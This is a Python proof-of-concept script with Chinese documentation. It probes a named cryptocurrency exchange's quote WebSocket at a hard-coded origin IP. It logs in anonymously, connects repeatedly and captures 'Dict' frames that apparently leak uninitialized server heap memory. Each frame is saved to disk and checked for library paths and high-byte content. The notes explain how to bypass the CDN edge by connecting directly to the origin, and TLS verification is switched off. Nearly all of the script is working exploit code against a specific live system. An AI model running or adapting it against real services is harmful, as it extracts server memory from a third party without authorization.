#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
BTCC tradfi 行情 WebSocket：匿名登录 + Dict 帧未初始化内存泄露探针
==================================================================

【现象】
wss://tradfi-quote.btcccdn.com/btcc_tradfi_quot/reqloginNew 无需任何凭据即可完成
WS 握手并 Login(code=0, uid="")，随后连续推送三类文本帧：
  1) "All Products" 全量产品表（约 61 KB）
  2) Login 回包（code=0, uid=""）
  3) Dict 全量字典（29554 字节；泄露时 52518 字节）
在 Dict 帧上，约一半连接会把服务端未初始化/复用的堆缓冲区直接序列化进 JSON 的
"Big" 字段：帧长从 29554 跳到 52518，内嵌 /usr/lib/x86_64-linux-gnu/gconv 等库
路径、大量 0x00 与高位字节（超过 1279 个控制/高位字节）。属未初始化内存泄露。

【前置】
- 443 可达；建议直连源站 IP（该资产在 EdgeOne 后，部分代理出口会被直接拒绝，
  因此不要走 mitm/系统代理）。零账号、零 token、零签名；Origin 可任意填。
- 仅用标准库（ssl + socket），不需要 websocket-client。
- 需要多次建连：这是概率性缺陷，单次不出现泄露不能判否。

【用法】
  python3 btcc_tradfi_ws_memleak.py                       # 默认 43.169.26.82 / 6 次
  python3 btcc_tradfi_ws_memleak.py <IP> <SNI> <N>
  DNS 正常时可把 IP 换成域名，脚本仍按 SNI 建链。
  每个 Dict 帧会落盘到 ./btcc_tradfi_dict_<n>.bin 便于取证比对。

【判据】
- 握手 HTTP/1.1 101，且收到 Login(code=0, uid="") → 匿名行情面成立。
- Dict 帧 >30000 字节 且 控制/高位字节 >100 且 b"/usr/lib" 出现多次
  → 未初始化内存泄露成立（positive）。
- 29554 字节 / ctrl=0 / usrlib=0 的正常帧是对照（negative）。

【失败常见原因】
- 走了 HTTP(S) 代理或 mitm：边缘拒绝或回 403，握手到不了 101 → 换直连出口。
- 漏掉 Upgrade/Connection 头 → 非 101。
- 只建连一次拿到 29554 字节就下"无泄露"结论 → 概率性缺陷，至少 5 次。
- 把 All Products 帧当成 Dict → 用 '"Big"' 键定位 Dict，不要按帧大小定位。

技术内容仅用于授权测试。
"""

import os
import sys
import ssl
import json
import time
import socket
import struct
import base64

IP = sys.argv[1] if len(sys.argv) > 1 else "43.169.26.82"
SNI = sys.argv[2] if len(sys.argv) > 2 else "tradfi-quote.btcccdn.com"
TRIES = int(sys.argv[3]) if len(sys.argv) > 3 else 6
PATH = "/btcc_tradfi_quot/reqloginNew"
ORIGIN = "https://www.btcc.com"


class WS(object):
    def __init__(self, ip, sni, path, origin, timeout=20):
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        raw = socket.create_connection((ip, 443), timeout=timeout)
        self.sock = ctx.wrap_socket(raw, server_hostname=sni)
        self.sock.settimeout(timeout)
        self.buf = b""
        key = base64.b64encode(os.urandom(16)).decode()
        req = (
            "GET %s HTTP/1.1\r\n"
            "Host: %s\r\n"
            "Upgrade: websocket\r\n"
            "Connection: Upgrade\r\n"
            "Sec-WebSocket-Key: %s\r\n"
            "Sec-WebSocket-Version: 13\r\n"
            "Origin: %s\r\n"
            "\r\n" % (path, sni, key, origin)
        )
        self.sock.sendall(req.encode())
        while b"\r\n\r\n" not in self.buf:
            chunk = self.sock.recv(4096)
            if not chunk:
                raise EOFError("handshake: connection closed")
            self.buf += chunk
        head, self.buf = self.buf.split(b"\r\n\r\n", 1)
        self.status_line = head.split(b"\r\n")[0].decode("latin-1")
        if " 101" not in self.status_line:
            raise RuntimeError("handshake failed: " + self.status_line)

    def _read(self, n):
        while len(self.buf) < n:
            chunk = self.sock.recv(65536)
            if not chunk:
                raise EOFError("ws: connection closed")
            self.buf += chunk
        out, self.buf = self.buf[:n], self.buf[n:]
        return out

    def _send_control(self, opcode, payload=b""):
        mask = os.urandom(4)
        data = bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
        self.sock.sendall(bytes([0x80 | opcode, 0x80 | len(payload)]) + mask + data)

    def send_text(self, text):
        data = text.encode()
        n = len(data)
        mask = os.urandom(4)
        hdr = b"\x81"
        if n < 126:
            hdr += bytes([0x80 | n])
        elif n < 65536:
            hdr += bytes([0x80 | 126]) + struct.pack("!H", n)
        else:
            hdr += bytes([0x80 | 127]) + struct.pack("!Q", n)
        self.sock.sendall(hdr + mask + bytes(b ^ mask[i % 4] for i, b in enumerate(data)))

    def recv_frame(self, timeout=20):
        self.sock.settimeout(timeout)
        h = self._read(2)
        fin = bool(h[0] & 0x80)
        op = h[0] & 0x0F
        masked = bool(h[1] & 0x80)
        ln = h[1] & 0x7F
        if ln == 126:
            ln = struct.unpack("!H", self._read(2))[0]
        elif ln == 127:
            ln = struct.unpack("!Q", self._read(8))[0]
        mask = self._read(4) if masked else None
        payload = self._read(ln) if ln else b""
        if mask:
            payload = bytes(b ^ mask[i % 4] for i, b in enumerate(payload))
        return fin, op, payload

    def recv_message(self, timeout=25):
        """跳过 ping/pong 并拼接分片，返回一条完整应用消息的原始字节"""
        parts = []
        while True:
            fin, op, payload = self.recv_frame(timeout)
            if op == 0x9:  # ping
                self._send_control(0xA, payload)
                continue
            if op == 0xA:  # pong
                continue
            if op == 0x8:  # close
                raise EOFError("ws close frame")
            parts.append(payload)
            if fin:
                return b"".join(parts)

    def close(self):
        try:
            self.sock.close()
        except Exception:
            pass


def scan(payload):
    """返回 (控制/高位字节数, b'/usr/lib' 出现次数)"""
    ctrl = sum(1 for b in payload if (b < 0x20 and b not in (9, 10, 13)) or b >= 0x80)
    return ctrl, payload.count(b"/usr/lib")


def find_big(msg):
    """在解析出的 JSON 里深度查找 "Big" 字段的值"""
    try:
        obj = json.loads(msg.decode("utf-8", "replace"))
    except Exception:
        return None

    def walk(o, depth=0):
        if depth > 5:
            return None
        if isinstance(o, dict):
            if "Big" in o:
                return o["Big"]
            for v in o.values():
                r = walk(v, depth + 1)
                if r is not None:
                    return r
        elif isinstance(o, list):
            for v in o:
                r = walk(v, depth + 1)
                if r is not None:
                    return r
        return None

    return walk(obj)


def one_session(idx):
    ws = WS(IP, SNI, PATH, ORIGIN)
    ms = str(int(time.time() * 1000))
    ws.send_text(json.dumps({"name": ms, "clienttype": 1, "company": 1, "seq": int(ms)},
                            separators=(",", ":")))
    frames = []
    dict_frame = None
    deadline = time.time() + 25
    while time.time() < deadline and dict_frame is None:
        try:
            msg = ws.recv_message()
        except Exception:
            break
        frames.append(len(msg))
        if b'"Big"' in msg:
            dict_frame = msg
    ws.close()

    if dict_frame is None:
        print("[%d] 未取到 Dict 帧 frames=%s" % (idx, frames))
        return False

    ctrl, usrlib = scan(dict_frame)
    big = find_big(dict_frame)
    name = "btcc_tradfi_dict_%d.bin" % idx
    with open(name, "wb") as f:
        f.write(dict_frame)

    leak = len(dict_frame) > 30000 and ctrl > 100 and usrlib > 0
    print("[%d] frames=%s dict=%dB ctrl/high=%d usrlib=%d Big=%r -> %s"
          % (idx, frames, len(dict_frame), ctrl, usrlib,
             (str(big)[:48] if big is not None else None),
             "LEAK" if leak else "normal"))
    return leak


def main():
    leaks = 0
    for i in range(1, TRIES + 1):
        try:
            if one_session(i):
                leaks += 1
        except Exception as e:
            print("[%d] error: %r" % (i, e))
        time.sleep(1)
    print("\n结论: %d/%d 次建连出现 Dict 帧未初始化内存泄露（%s）"
          % (leaks, TRIES,
             "成立" if leaks else "本次未复现，概率性缺陷，继续重试或换直连出口"))


if __name__ == "__main__":
    main()